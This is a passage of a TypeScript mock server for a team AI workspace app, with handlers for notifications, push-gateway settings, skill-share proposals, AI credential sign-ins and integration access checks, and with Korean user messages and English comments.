      if (c.body.requestId !== `schedule-review-${x.id}`) throw new Fail('conflict', 409, '예약 작업이나 연결 서비스가 그 사이에 바뀌었어요. 카드를 다시 확인해 주세요.', undefined, { reason: 'schedule_card_changed' })
      if (c.body.answer === 'resume') Object.assign(x, { needsReview: false, reviewSince: null, enabled: true, nextRunAt: new Date(Date.now() + 86400_000).toISOString() })
      const { userId: _, ...out } = x
      return out
    },
    listSchedulesAwaitingReview: () => ({ items: this.schedules.filter((x) => x.needsReview).map((x) => ({
      id: x.id, user: { id: x.userId, name: this.users.find((u) => u.id === x.userId)?.name ?? x.userId }, repeat: x.repeat, time: x.time, weekday: x.weekday, day: x.day, date: x.date, reviewSince: x.reviewSince ?? null,
    })) }),
    listScheduleTemplates: () => ({ items: [{ id: 'daily-file-index', version: 1, repeat: 'daily' }, { id: 'weekly-summary', version: 1, repeat: 'weekly' }], timeZone: 'Asia/Seoul' }),
    listNotifications: (c) => {
      const mine = this.inbox.filter((n) => n.userId === c.user.id)
      // no room rows here (the specs that need them answer GET /api/notifications themselves); a chat-thread notice is a
      // conversation row (the server's CHAT_THREAD_ROW): only=rooms has those alone, only=notices all the others
      const items = mine.map((n) => this.inboxItem(n))
      const thread = (x: { code: string }) => x.code === 'chat.thread_reply'
      const unread = items.filter((x) => !x.readAt).length, threadUnread = items.filter((x) => !x.readAt && thread(x)).length
      // 나를 부른 것: the server's callsUnreadCount, by the shared rule
      const calls = items.filter((x) => !x.readAt && activityTabHas(x, 'calls')).length
      return { items: c.query.only === 'rooms' ? items.filter(thread) : c.query.only === 'notices' ? items.filter((x) => !thread(x)) : items, nextCursor: null, unreadCount: unread, callsUnreadCount: calls, roomUnreadCount: threadUnread, noticeUnreadCount: unread - threadUnread }
    },
    getNotification: (c) => this.inboxItem(this.inbox.find((n) => n.id === c.params.id && n.userId === c.user.id) ?? fail('not_found', 404)),
    // the server's rule (server/src/notifications/service.ts readAll): All every unread notice of mine, a tab its own
    markAllNotificationsRead: (c) => {
      let read = 0
      for (const n of this.inbox) {
        if (n.userId !== c.user.id || n.readAt) continue
        const item = this.inboxItem(n)
        const conversation = !!item.room || item.code === 'chat.thread_reply'
        if (c.body.only === 'rooms' && !conversation) continue
        if (c.body.only === 'notices' && conversation) continue
        if (!activityTabHas(item, c.body.tab)) continue
        n.readAt = now()
        read++
      }
      if (read) this.publish({ type: 'notice', data: { level: 'info', code: 'notifications.changed', message: '' } })
      return { read }
    },
    markNotificationRead: (c) => {
      const n = this.inbox.find((x) => x.id === c.params.id && x.userId === c.user.id) ?? fail('not_found', 404)
      n.readAt ??= now()
      this.publish({ type: 'notice', data: { level: 'info', code: 'notifications.changed', message: '' } })
      return this.inboxItem(n)
    },
    getNotificationPreferences: () => this.notifyPrefs,
    // the server's rule for the older apps' roomMessages (server/src/notifications/preferences.ts savePreferences)
    updateNotificationPreferences: (c) => {
      const b = c.body
      const level = b.roomLevel ?? (b.roomMessages === false ? 'none' : b.roomMessages === true && this.notifyPrefs.roomLevel === 'none' ? 'direct' : this.notifyPrefs.roomLevel)
      this.notifyPrefs = { ...this.notifyPrefs, ...b, roomLevel: level, roomMessages: level !== 'none', quietHours: b.quietHours ?? this.notifyPrefs.quietHours, roomThreadReplies: b.roomThreadReplies ?? this.notifyPrefs.roomThreadReplies }
      return this.notifyPrefs
    },
    getPushSettings: () => ({ configured: false, enabled: false, publicKey: null, subscriptionId: null }),
    // like server/src/routes/push.ts: locked by the server's config; a custom address is saved only when it answers as a
    // gateway (here: any https://<host> whose name does not start with "not-"; "down." answers nothing)
    getPushGateway: () => this.pushGateway,
    setPushGateway: (c) => {
      if (this.pushGateway.lockedBy) fail('conflict', 409, undefined, undefined, { reason: 'locked' })
      if (c.body.choice === 'custom') {
        const m = /^https:\/\/([a-z0-9-]+(?:\.[a-z0-9-]+)+)\/?$/.exec((c.body.url ?? '').trim())
        if (!m) fail('validation', 400, undefined, { 'body.url': 'address' }, { reason: 'address' })
        if (m![1]!.startsWith('down.')) fail('validation', 400, undefined, { 'body.url': 'unreachable' }, { reason: 'unreachable' })
        if (m![1]!.startsWith('not-')) fail('validation', 400, undefined, { 'body.url': 'not_gateway' }, { reason: 'not_gateway' })
        this.pushGateway = { ...this.pushGateway, choice: 'custom', url: `https://${m![1]}` }
      } else this.pushGateway = { ...this.pushGateway, choice: c.body.choice, url: null }
      return this.pushGateway
    },
    // ---------------- 내 스킬 가져오기 (shared/src/api/skill-shares.ts, docs/DECISIONS.md "SK") ----------------
    // The team connector is on here (GET /api/connectors/remote: configured, at this server's /mcp), so the welcome
    // step shows its Claude Code line. A share proposal is a fixed, realistic one whatever was sent (the server's
    // checks and AI are not mocked): 10 candidates from a folder (3 recommended: one with a file, one similar to a team
    // skill and merged by default; 4 other: personal, a personal path, two dev; 3 excluded: a secret, scripts, a
    // plugin), a CLAUDE.md rule of 5 lines with 12 dropped; from Claude Code (POST with source "claude_code", as the
    // share_skills tool would) 12 candidates from 2 projects and two tools. It reads `checking` (every row unjudged)
    // for the first two reads and `ready` from the third. Applying writes the ticked skills as team skills, opens a
    // chat for a merge and records the welcome progress's shared skills. The proposals belong to the server's
    // generation, so /__test/reset clears them.
    ...((): Partial<Record<ApiName, Handler>> => {
      type Share = import('@mycel/shared/api').SkillShare
      type Cand = import('@mycel/shared/api').ShareCandidate
      // group: the group it goes to (docs/DECISIONS.md "Group skills"), null for the team
      type Row = { share: Share; owner: string; reads: number; group: string | null }
      const self = this as unknown as { skillShareState?: { gen: number; rows: Row[] } }
      const rows = (): Row[] => {
        if (self.skillShareState?.gen !== this.generation) self.skillShareState = { gen: this.generation, rows: [] }
        return self.skillShareState.rows
      }
      /** a member of a group with a folder of its own (the groups Admin › Groups made): they write its skills */
      const writes = (u: User, groupId: string) => this.groupSkillRoots(u).some((g) => g.id === groupId)
      // the proposer's own; a share to a group also for its members who may write its skills (server: share.ts ownRow)
      const mine = (c: Ctx) => rows().find((r) => r.share.id === c.params.id && (r.owner === c.user.id || (r.group !== null && writes(c.user, r.group)))) ?? fail('not_found', 404)
      /** what the caller reads of a share: where it goes, who proposed it, whether they may apply it */
      const forCaller = (r: Row, s: Share, u: User): Share => {
        const g = r.group ? this.groups.find((x) => x.id === r.group) : null
        const own = r.owner === u.id
        const open = s.status === 'checking' || s.status === 'ready'
        return {
          ...s, targetGroup: r.group ? { id: r.group, name: g?.name ?? null } : null,
          proposer: { id: r.owner, name: this.users.find((x) => x.id === r.owner)?.name ?? r.owner }, mine: own,
          canApply: r.group ? writes(u, r.group) : own, targets: own && open ? this.groupSkillRoots(u).map((x) => ({ id: x.id, name: x.name })) : [],
        }
      }
      const cand = (name: string, title: string, group: Cand['group'], reason: Cand['reason'], o: Partial<Cand> = {}): Cand => ({
        name, title, description: `${title} — ${name}`, origin: 'user', project: null, group, reason, detail: null, personalPath: false,
        files: group === 'excluded' ? [] : [{ path: 'SKILL.md', bytes: 1200 }], scriptsDropped: 0, sameName: null, similar: null, action: 'add', applied: null, ...o,
      })
      const fixture = (cc: boolean): Cand[] => [
        cand('weekly-report', '주간 업무 보고', 'recommended', 'team_any'),
        cand('quote-draft', '견적서 초안', 'recommended', 'with_file', { detail: '견적 양식', files: [{ path: 'SKILL.md', bytes: 1400 }, { path: 'templates/견적 양식.md', bytes: 2100 }] }),
        cand('meeting-notes', '회의록 정리', 'recommended', 'similar', { detail: '회의록 요약', similar: { path: 'skills/meetings/summary/SKILL.md', title: '회의록 요약' }, action: 'merge' }),
        cand('my-schedule', '내 일정 정리', 'other', 'personal'),
        cand('vendor-mail', '거래처 메일', 'other', 'personal_path', { personalPath: true }),
        cand('commit-message', '커밋 메시지', 'other', 'dev'),
        cand('pr-review', 'PR 리뷰', 'other', 'dev', { scriptsDropped: 1 }),
        ...(cc ? [cand('standup', '스탠드업 메모', 'other', 'personal', { origin: 'project', project: 'acme-web' }), cand('api-docs', 'API 문서', 'other', 'dev', { origin: 'project', project: 'acme-api' })] : []),
        cand('slack-notify', '슬랙 알림', 'excluded', 'secret', { detail: 'slack' }),
        cand('deploy', '배포하기', 'excluded', 'scripts'),
        cand('frontend-design', 'frontend-design', 'excluded', 'plugin', { origin: 'plugin' }),
      ]
      /** what a read shows: unjudged while checking */
      const view = (r: Row): Share => r.share.status !== 'checking' ? r.share
        : { ...r.share, candidates: r.share.candidates.map((x) => (x.group === 'excluded' ? x : { ...x, group: 'other', reason: 'unjudged', detail: null, action: x.sameName ? 'merge' : 'add' })) }
      const read = (r: Row): Share => {
        // held (/__test/share-hold): checking until the page ends it (stop-check)
        if (r.share.status === 'checking' && !this.shareHold && ++r.reads > 2) r.share = { ...r.share, status: 'ready', ai: 'done' }
        return view(r)
      }
      const skillText = (name: string, title: string) => `---\nname: ${name}\ndescription: ${title}\nmetadata:\n  title: ${title}\n---\n# ${title}\n`
      const put = (path: string, text: string) => {
        for (let d = path.lastIndexOf('/'); d > 0; d = path.lastIndexOf('/', d - 1)) this.files.set(path.slice(0, d), this.files.get(path.slice(0, d)) ?? { type: 'folder', mtime: now() })
        this.putFile(path, text)
      }
      return {
        listRemoteConnectors: (c) => ({ configured: true, resource: `${new URL(c.req.url).origin}/mcp`, items: [] }),
        createSkillShare: (c) => {
          const b = c.body as import('@mycel/shared/api').CreateSkillShare
          const cc = b.source === 'claude_code' || b.source === 'codex'
          const at = now()
          const share: Share = {
            id: uuidv7(), source: b.source, app: b.source === 'codex' ? 'codex' : b.app ?? 'claude', status: 'checking', where: cc ? null : b.where ?? '.claude', projects: cc ? b.projects ?? 2 : null,
            createdAt: at, updatedAt: at, expiresAt: new Date(Date.now() + 7 * 86400_000).toISOString(), ai: 'pending', candidates: fixture(cc),
            rule: { lines: 5, dropped: 12, path: null, text: '- 보고서는 결론부터 짧게 써요\n- 숫자는 표로 정리해요\n- 고객 이름은 회사 공식 표기를 따라요\n- 일정은 YYYY-MM-DD로 적어요\n- 모르면 추측하지 말고 물어봐요' },
            tools: cc ? [{ name: 'Notion', url: 'https://mcp.notion.com/mcp', auth: 'oauth', header: null, templateId: null, error: null }, { name: 'Linear', url: 'https://mcp.linear.app/mcp', auth: 'oauth', header: null, templateId: null, error: null }] : [],
            landing: null,
          }
          const group = b.group ?? null
          if (group && !writes(c.user, group)) fail('validation', 400, '이 부서의 스킬 폴더에 넣을 수 있는 부서 멤버만 할 수 있어요.')
          const r: Row = { share, owner: c.user.id, reads: 0, group }
          rows().push(r)
          return forCaller(r, view(r), c.user)
        },
        listSkillShares: (c) => ({
          items: rows().filter((r) => (c.query.scope === 'review'
            ? r.owner !== c.user.id && r.group !== null && writes(c.user, r.group) && (r.share.status === 'checking' || r.share.status === 'ready')
            : r.owner === c.user.id) && (!c.query.status || r.share.status === c.query.status) && (!c.query.source || r.share.source === c.query.source))
            .slice().reverse().map((r) => forCaller(r, read(r), c.user)),
        }),
        getSkillShare: (c) => { const r = mine(c); return forCaller(r, read(r), c.user) },
        setSkillShareTarget: (c) => {
          const r = rows().find((x) => x.share.id === c.params.id && x.owner === c.user.id) ?? fail('not_found', 404)
          const to = (c.body as { group: string | null }).group
          if (to && !writes(c.user, to)) fail('validation', 400, '이 부서의 스킬 폴더에 넣을 수 있는 부서 멤버만 할 수 있어요.')
          if (r.share.candidates.some((x) => x.applied)) fail('conflict', 409, '이미 일부를 넣은 공유 제안은 보낼 곳을 바꿀 수 없어요.')
          r.group = to
          return forCaller(r, read(r), c.user)
        },
        applySkillShare: (c) => {
          const r = mine(c)
          if (r.share.status !== 'ready') fail('conflict', 409, r.share.status === 'checking' ? '아직 확인하는 중이에요.' : '이 제안은 이미 끝났어요.')
          if (r.group ? !writes(c.user, r.group) : r.owner !== c.user.id) fail('forbidden', 403)
          // a share to a group writes into that group's skills folder, its skills only (no team rule, no tools)
          const root = r.group ? this.groupSkillRoots(c.user).find((g) => g.id === r.group)!.root : 'skills'
          const b0 = c.body as import('@mycel/shared/api').ApplySkillShare
          const b = r.group ? { ...b0, rule: false, tools: [] } : b0
          const candidates = r.share.candidates.map((x) => ({ ...x }))
          const added: { path: string; title: string; recommended: boolean }[] = []
          for (const s of b.skills) {
            const x = candidates.find((y) => y.name === s.name && y.group !== 'excluded') ?? fail('validation', 400, `${s.name}: 공유할 수 없는 스킬이에요.`)
            const title = x.title ?? x.name
            if (s.action === 'merge' && (x.sameName || x.similar)) {
              const target = (x.sameName ?? x.similar)!.path
              // while the owner's welcome steps are unfinished a merge waits for their end (docs/DECISIONS.md "W5")
              if (this.welcome && !this.welcome.finishedAt && c.user.role === 'owner') { x.applied = { status: 'later', path: target, chatId: null, error: null }; continue }
              const chat: Chat = { id: uuidv7(), projectId: null, title: `${title} 합치기`, engine: 'claude-code', model: null, createdAt: now(), updatedAt: now(), deletedAt: null, runState: 'idle' }
              this.chats.push(chat)
              x.applied = { status: 'merge', path: target, chatId: chat.id, error: null }
            } else {
              const name = s.action === 'separate' ? s.as ?? `${x.name}-2` : x.name
              const path = `${root}/${name}/SKILL.md`
              put(path, skillText(name, title))
              x.applied = { status: 'added', path, chatId: null, error: null }
              added.push({ path, title, recommended: x.group === 'recommended' })
            }
          }
          const rule = r.share.rule && b.rule ? { ...r.share.rule, path: 'skills/일하는-방식.md' } : r.share.rule
          if (rule?.path && b.rule) put(rule.path, rule.text)
          const tools = r.share.tools.map((x) => (b.tools?.includes(x.name) ? { ...x, templateId: uuidv7() } : x))
          const landing = r.group ? null : (added.find((x) => x.recommended) ?? added[0])?.path ?? null
          r.share = { ...r.share, status: 'applied', candidates, rule, tools, landing, updatedAt: now() }
          // applying a share anywhere marks 내 스킬 done for the owner (server: onboarding/welcome.ts recordShared)
          if (r.group) return forCaller(r, r.share, c.user)
          if (this.welcome && c.user.role === 'owner') {
            const w = { ...this.welcome, steps: { ...this.welcome.steps, skills: 'done' as const } }
            delete w.skillsLater
            if (added.length) w.shared = { at: this.welcome.shared?.at ?? now(), skills: [...(this.welcome.shared?.skills ?? []), ...added.map(({ path, title }) => ({ path, title }))], landing: this.welcome.shared?.landing ?? landing }
            this.welcome = this.welcomeSaved(w, now())
          }
          return forCaller(r, r.share, c.user)
        },
        // the page ends a check (server: skills/share.ts stopSkillShareCheck): ready, nothing recommended (ai failed)
        stopSkillShareCheck: (c) => {
          const r = rows().find((x) => x.share.id === c.params.id && x.owner === c.user.id) ?? fail('not_found', 404)
          if (r.share.status === 'checking') {
            r.share = { ...r.share, status: 'ready', ai: 'failed', candidates: r.share.candidates.map((x) => (x.group === 'excluded' ? x : { ...x, group: 'other', reason: x.personalPath ? 'personal_path' : 'unjudged', detail: null, similar: null, action: x.sameName ? 'merge' : 'add' })), rule: null, updatedAt: now() }
          }
          return forCaller(r, view(r), c.user)
        },
        dismissSkillShare: (c) => {
          const r = mine(c)
          // the names and descriptions go with it (server: skills/share.ts close)
          if (r.share.status === 'checking' || r.share.status === 'ready') r.share = { ...r.share, status: 'dismissed', candidates: [], rule: null, tools: [], updatedAt: now() }
          return undefined
        },
      }
    })(),
    // ---------------- 내 스킬 가져오기 end ----------------
    connectInfo: () => ({ teamId: 'team-acme', lanCertSha256: null, lanPort: 8443, lanHosts: [], canonicalOrigin: null }),
  }

  // ---------------- AI connections ----------------
  credentialView(c: Credential): Credential {
    return !c.owner && !c.disabled && (c.kind === 'anthropic-oauth' || c.kind === 'chatgpt') && !this.credSharedSubscriptions
      ? { ...c, state: 'sharing_off', detail: 'Shared subscriptions are off.' } : c
  }
  /** A group or person deleted: their AI connection assignments go, and a team connection left with none is switched
   * off rather than serving the whole team (the server's credentials/assignees.ts). */
  dropAssignee(subjectType: 'group' | 'user', subjectId: string) {
    for (const c of this.credentials) {
      if (!c.assignments.some((a) => a.subjectType === subjectType && a.subjectId === subjectId)) continue
      c.assignments = c.assignments.filter((a) => !(a.subjectType === subjectType && a.subjectId === subjectId))
      if (!c.assignments.length && c.scope === 'team' && !c.disabled) { c.disabled = true; c.state = 'disabled' }
    }
  }

  async addCredential(user: User, body: { kind: CredentialKind; label: string; sealed: never; acknowledgedPlanNotice?: boolean; assignments?: { subjectType: 'group' | 'user'; subjectId: string }[] }, personal: boolean): Promise<Credential> {
    if (!personal && (body.kind === 'anthropic-oauth' || body.kind === 'chatgpt') && !this.credSharedSubscriptions) fail('forbidden', 403)
    const secret = await this.sealer.unseal(body.sealed, 'credential.create').catch(() => fail('validation', 400, '보낸 값을 열 수 없어요.'))
    const re = body.kind === 'anthropic-oauth' ? /^sk-ant-oat\d{2}-/ : body.kind === 'anthropic-api-key' ? /^sk-ant-api\d{2}-/ : /^sk-(?!ant-)/
    if (!re.test(secret)) fail('validation', 400, '이 종류의 토큰·키가 아니에요.', { 'body.sealed': 'not a token of this kind' })
    if (body.kind === 'anthropic-oauth' && body.acknowledgedPlanNotice !== true) fail('validation', 400, '구독 요금제 안내를 확인해 주세요.')
    const c = this.newCredential(user, body.kind, body.label, personal, secret.includes('unverified') ? 'unverified' : 'ok')
    c.assignments = (body.assignments ?? []).map((a) => ({ ...a, name: a.subjectType === 'group' ? this.groups.find((g) => g.id === a.subjectId)?.name ?? a.subjectId : this.users.find((u) => u.id === a.subjectId)?.name ?? a.subjectId }))
    if (body.kind.endsWith('api-key')) c.hint = secret.slice(-4)
    this.credentials.push(c)
    return c
  }
  newCredential(user: User, kind: CredentialKind, label: string, personal: boolean, state: Credential['state']): Credential {
    return {
      id: uuidv7(), kind, label, scope: personal ? 'personal' : 'team', owner: personal ? { id: user.id, name: user.name } : null, assignments: [],
      priority: (this.credentials.length + 1) * 10, disabled: false, state, detail: state === 'unverified' ? '첫 질문 때 확인돼요.' : null, hint: null, planType: kind === 'chatgpt' ? 'pro' : null,
      expiresAt: kind === 'anthropic-oauth' ? new Date(Date.now() + 365 * 86400_000).toISOString() : null, limitedUntil: null, checkedAt: state === 'ok' ? now() : null, lastUsedAt: null,
      spendLimit: { usd: null, tokens: null, action: 'block' }, month: { usd: 0, tokens: 0, requests: 0 }, createdAt: now(),
    }
  }
  /** a ChatGPT sign-in: the code after a moment, then the connection. A Claude sign-in: the authorize address after a
   * moment, then it waits for the pasted code (good-code#good-state connects, anything else is a wrong code). */
  startLogin(user: User, label: string, personal: boolean, reconnectId?: string, kind: CredentialLogin['kind'] = 'chatgpt'): CredentialLogin {
    // one sign-in at a time (like the server, credentials/login.ts): everyone hears when it ends at the latest; its
    // starter gets its id to stop it; the owner or an admin (the admin door) is told whose it is and can stop it
    const running = [...this.credLogins.values()].find((x) => x.state === 'starting' || x.state === 'code' || x.state === 'checking')
    if (running) {
      const mine = running.userId === user.id
      const staff = user.role !== 'member' && !personal
      fail('busy', 409, '다른 AI 로그인이 진행 중이에요. 하나씩만 할 수 있어요.', undefined, { reason: 'login_busy', expiresAt: running.expiresAt, ...(mine ? { mine: true } : {}),
        ...(mine || staff ? { loginId: running.loginId, personal: running.personal } : {}), ...(staff ? { starter: this.users.find((u) => u.id === running.userId)?.name ?? '' } : {}) })
    }
    const loginId = 'login' + uuidv7().replace(/-/g, '')
    const l = { loginId, kind, state: 'starting' as CredentialLogin['state'], url: null as string | null, code: null as string | null, expiresAt: new Date(Date.now() + 16 * 60_000).toISOString(), credential: null as Credential | null, reason: null as string | null, userId: user.id, personal, label, reconnectId }
    this.credLogins.set(loginId, l)
    const pub = () => this.publish({ type: 'credential.login', data: this.loginView(l) })
    if (kind === 'anthropic-oauth') {
      setTimeout(() => { if (l.state !== 'starting') return; l.state = 'code'; l.url = MOCK_CLAUDE_AUTHORIZE; pub() }, 150)
      return this.loginView(l)
    }
    setTimeout(() => { if (l.state !== 'starting') return; l.state = 'code'; l.url = 'https://auth.openai.com/codex/device'; l.code = 'WXYZ-12AB3'; pub() }, 150)
    setTimeout(() => {
      if (l.state !== 'code') return
      if (!(personal ? this.personalAllowed(user.id) : this.credSharedSubscriptions)) { l.state = 'failed'; l.reason = 'policy_changed'; pub(); return }
      if (reconnectId) { const x = this.credentials.find((y) => y.id === reconnectId); if (x) { x.state = 'ok'; x.detail = null; l.credential = x } }
      else { const c = this.newCredential(user, 'chatgpt', label, personal, 'ok'); this.credentials.push(c); l.credential = c }
      // like the server (credentials/store.ts connectionsChanged): open screens ask GET /api/engines again, then "done"
      if (!personal) this.codexSignedIn = true
      this.publish({ type: 'notice', data: { level: 'info', code: 'engine_choice_changed', message: '' } })
      l.state = 'done'; pub()
    }, 1200)
    return this.loginView(l)
  }
  loginView(l: Omit<CredentialLogin, 'personal'> & { userId: string; personal: boolean; label: string; reconnectId?: string }): CredentialLogin {
    const { userId: _u, personal, label: _l, reconnectId: _r, ...data } = l
    // a person's own sign-in says so, as the server does (server/src/credentials/login.ts)
    return personal ? { ...data, personal: true } : data
  }
  /** the Claude code the person pasted (sealed like a token, opened with the server's real sealing code) */
  async loginCode(id: string, user: User, sealed: SealedSecret): Promise<CredentialLogin> {
    const l = this.credLogins.get(id)
    if (!l || l.userId !== user.id) return fail('not_found', 404)
    const code = (await this.sealer.unseal(sealed, 'credential.login-code').catch(() => fail('validation', 400, '보낸 값을 열 수 없어요.'))).trim()
    if (l.kind !== 'anthropic-oauth' || l.state !== 'code') return fail('conflict', 409, '이 로그인은 지금 코드를 받지 않아요. 다시 시작해 주세요.')
    if (!/^[A-Za-z0-9._~-]{1,512}#[A-Za-z0-9._~-]{1,512}$/.test(code)) return fail('validation', 400, 'Claude가 승인 뒤에 보여 준 코드 전체를 붙여 넣어 주세요(중간에 #가 있어요).')
    l.state = 'checking'
    const pub = () => this.publish({ type: 'credential.login', data: this.loginView(l) })
    pub()
    setTimeout(() => {
      if (l.state !== 'checking') return
      if (code === 'odd-code#good-state') { l.state = 'failed'; l.reason = 'token_unreadable'; pub(); return }
      if (code !== 'good-code#good-state') { l.state = 'failed'; l.reason = 'bad_code'; pub(); return }
      if (l.reconnectId) { const x = this.credentials.find((y) => y.id === l.reconnectId); if (x) { x.state = 'ok'; x.detail = null; l.credential = x } }
      else { const c = this.newCredential(user, 'anthropic-oauth', l.label, l.personal, 'ok'); this.credentials.push(c); l.credential = c }
      l.state = 'done'; pub()
    }, 1500)
    return this.loginView(l)
  }
  loginOf(id: string, user: User): CredentialLogin {
    const l = this.credLogins.get(id)
    if (!l || l.userId !== user.id) return fail('not_found', 404)
    return this.loginView(l)
  }
  cancelLogin(id: string, user: User, anyLogin = false) {
    const l = this.credLogins.get(id)
    if (!l || (l.userId !== user.id && !anyLogin)) fail('not_found', 404)
    // like the server while it saves the new token: 409 (here for the whole check)
    if (l!.state === 'checking') fail('conflict', 409, '새 토큰을 확인하고 저장하는 중이에요. 곧 끝나요.')
    if (l!.state === 'starting' || l!.state === 'code') { l!.state = 'cancelled'; this.publish({ type: 'credential.login', data: this.loginView(l!) }) }
  }

  // ---------------- external services ----------------
  integrationView(x: MockIntegration, u: User): Integration {
    const canManage = x.scope === 'personal' ? x.ownerId === u.id : u.role !== 'member'
    const { ownerId: _o, checks: _c, disabledTools: _d, ...rest } = x
    // like store.ts view: the own app is for whoever manages the connection (a template's app is the admin's)
    return { ...rest, iconVersion: this.integrationIcons.get(x.id)?.version ?? null, hasSecret: this.integrationSecrets.has(x.id), access: x.scope === 'team' && canManage ? x.access : null, canManage, oauthClient: canManage && !x.templateId ? x.oauthClient ?? null : null,
      // like store.ts offByTeam: a member's own one (not from a template) while the team has them off
      ...(x.scope === 'personal' && !x.templateId && !this.settings.personalIntegrations ? { personalOff: true as const } : {}) }
  }
  /** like service.ts appFrom / nextApp: an own app is for sign-in; an API's sign-in needs one with both addresses; the
   * secret is write-only (kept while the client ID stays). `changed`: another ID, secret, address or scope. */
  nextApp(kind: IntegrationKind, auth: IntegrationAuth, prev: OAuthClientView | null | undefined, input: OAuthClientInput | null | undefined): { app: OAuthClientView | null; changed: boolean } {
    if (input && auth !== 'oauth') fail('validation', 400, '앱(Client ID)은 로그인 방식에서만 넣을 수 있어요.', { 'body.oauthClient': 'sign-in only' })
    let app: OAuthClientView | null = prev ?? null
    let changed = false
    if (auth !== 'oauth' || input === null) { changed = !!prev; app = null }
    else if (input) {
      app = { clientId: input.clientId, authorizationUrl: input.authorizationUrl ?? null, tokenUrl: input.tokenUrl ?? null, scope: input.scope ?? null,
        hasSecret: input.clientSecret ? true : !!prev?.hasSecret && prev.clientId === input.clientId }
      changed = !prev || prev.clientId !== app.clientId || prev.authorizationUrl !== app.authorizationUrl || prev.tokenUrl !== app.tokenUrl || prev.scope !== app.scope || !!input.clientSecret || prev.hasSecret !== app.hasSecret
    }
    if (auth === 'oauth' && kind === 'http' && !app?.tokenUrl) fail('validation', 400, 'API에 로그인하려면 서비스에서 만든 앱의 Client ID와 로그인 주소, 토큰 주소가 필요해요.', { 'body.oauthClient': 'an app with its addresses' })
    return { app, changed }
  }
  /** may use it in their chats: the owner of a personal one; the access rule of a team one (admins are not implied) */
  requestState(r: IntegrationRequest): IntegrationRequest['state'] {
    return r.state === 'waiting' && Date.parse(r.expiresAt) <= Date.now() ? 'expired' : r.state
  }
  requestView(r: IntegrationRequest & { integrationId: string | null }): IntegrationRequest {
    const { integrationId: _, ...out } = r
    return { ...out, state: this.requestState(r), link: `http://127.0.0.1:${process.env.MOCK_PORT ?? 19143}/settings/integrations?request=${r.id}` }
  }
  /** the member it asks; anyone else (admins included) finds nothing */
  myRequest(u: User, id: string) {
    return this.integrationRequests.find((r) => r.id === id && r.user.id === u.id) ?? fail('not_found', 404)
  }
  waitingRequest<T extends IntegrationRequest>(r: T): T {
    const state = this.requestState(r)
    if (state !== 'waiting') throw new Fail('conflict', 409, '이 요청은 더 이상 기다리고 있지 않아요.', undefined, { state })
    return r
  }
  /** the company's own Google app (GoogleOwnAppStatus): available on a hosted team only, as the hosting service is the
   * Google sign-in there; never the client */
  googleOwnStatus() {
    const o = this.googleOwn
    const counts = this.googleApps.signInCounts()
    const blocked = o.hosted ? null : 'not_service' as const
    const address = 'https://acme.example.com'
    return {
      available: blocked === null, blocked, active: o.active, stale: o.active && o.stale, canGoBack: o.canGoBack, setBy: o.active ? o.by : null, setAt: o.active ? o.at : null,
      people: o.people ?? counts.people.size, shared: o.shared ?? this.driveShares.length + counts.teams,
      returnAddresses: o.hosted ? { drive: `${address}/api/integrations/google-drive/callback`, apps: `${address}/api/integrations/google-apps/callback` } : null,
    }
  }
  /** a new Google app: every sign-in made with the other one needs a new one (people's, the shared ones) */
  googleSignInsEnded() {
    this.googleApps.signInsEnded()
    this.driveShares = this.driveShares.map((x) => ({ ...x, status: 'needs_reconnect' as const, reason: 'client_changed' as const }))
  }
  /** the status read's summary of the Drive shared with the team (the first that works, else the first): no folders */
  driveTeamShare() {
    const x = this.driveShares.find((y) => y.status === 'connected') ?? this.driveShares[0]
    return x ? { id: x.id, name: x.name, account: x.account, status: x.status, usedBy: this.driveShareUsers(x), nobody: !x.access.everyone && !x.access.groups.length && !x.access.users.length } : null
  }
  driveAdminStatus() {
    if (this.googleOwn.hosted) {
      // the hosting service sets it up (blocked "hosted"); with the company's app it is a client.json of the server's
      return { configured: true, source: this.googleOwn.active ? 'server' as const : 'service' as const, canSetUp: false, blocked: 'hosted' as const, redirectUri: null,
        connectedMembers: 0, membersCanConnect: this.driveMembers, sharesOn: this.driveShares.filter((x) => x.status === 'connected').length, teamShare: this.driveTeamShare() }
    }
    const configured = this.driveClient !== 'none'
    return { configured, source: configured ? 'app' as const : 'none' as const, canSetUp: true, blocked: null,
      redirectUri: 'https://team.example.test/api/integrations/google-drive/callback', connectedMembers: 0,
      membersCanConnect: this.driveMembers, sharesOn: configured ? this.driveShares.filter((x) => x.status === 'connected').length : 0, teamShare: configured ? this.driveTeamShare() : null }
  }
  /** the speech provider the server reads: the admin's choice, else OpenRouter while the team's key is set, else off */
  speechNow(): 'off' | 'openrouter' | 'local' {
    return this.speechChosen ? this.settings.speechProvider : this.speechKey.set ? 'openrouter' : 'off'
  }
  driveTopFolders(): MockDriveFolder[] {
    return [{ id: 'drive-team', name: 'Team Drive', kind: 'drive' }, { id: 'folder-finance', name: 'Finance', kind: 'folder' }, { id: 'folder-hr', name: 'HR', kind: 'folder' }, { id: 'folder-marketing', name: 'Marketing', kind: 'folder' }]
  }
  driveShareCovers(x: MockDriveShare, u: User): boolean {
    return x.access.everyone || x.access.users.includes(u.id) || x.access.groups.some((g) => u.groupIds.includes(g))
  }
  /** the Google app in the path, or not found */
  gappId(raw: string | undefined): GoogleAppId { return this.googleApps.app(raw ?? '') ? raw as GoogleAppId : fail('not_found', 404) }
  driveShareUsers(x: MockDriveShare): number {
    return this.users.filter((u) => u.status === 'active' && this.driveShareCovers(x, u)).length
  }
  templateCovers(t: { access: IntegrationAccess }, u: User): boolean {
    return t.access.everyone || t.access.users.includes(u.id) || t.access.groups.some((g) => u.groupIds.includes(g))
  }
  templateView(t: Omit<IntegrationTemplate, 'connected'> & { version: number }): IntegrationTemplate {
    const { version: _v, ...rest } = t
    return { ...rest, connected: this.integrations.filter((x) => x.templateId === t.id && this.integrationSecrets.has(x.id)).length }
  }
  integrationAllows(x: MockIntegration, u: User): boolean {
    if (x.scope === 'personal' && x.templateId) {
      const t = this.integrationTemplates.find((y) => y.id === x.templateId)
      return x.ownerId === u.id && !!t && this.templateCovers(t, u)
    }
    if (x.scope === 'personal') return x.ownerId === u.id
    const a = x.access ?? NO_ACCESS
    return a.everyone || a.users.includes(u.id) || a.groups.some((g) => u.groupIds.includes(g))
  }
  /** the owner of a personal connection, an admin for a team one; someone else's personal connection does not exist */
  manageableIntegration(u: User, id: string): MockIntegration {
    const x = this.integrations.find((y) => y.id === id)
    if (!x || (x.scope === 'personal' && x.ownerId !== u.id) || (x.scope === 'team' && u.role === 'member' && !this.integrationAllows(x, u))) return fail('not_found', 404)
    if (x.scope === 'team' && u.role === 'member') fail('forbidden', 403)
    return x
  }
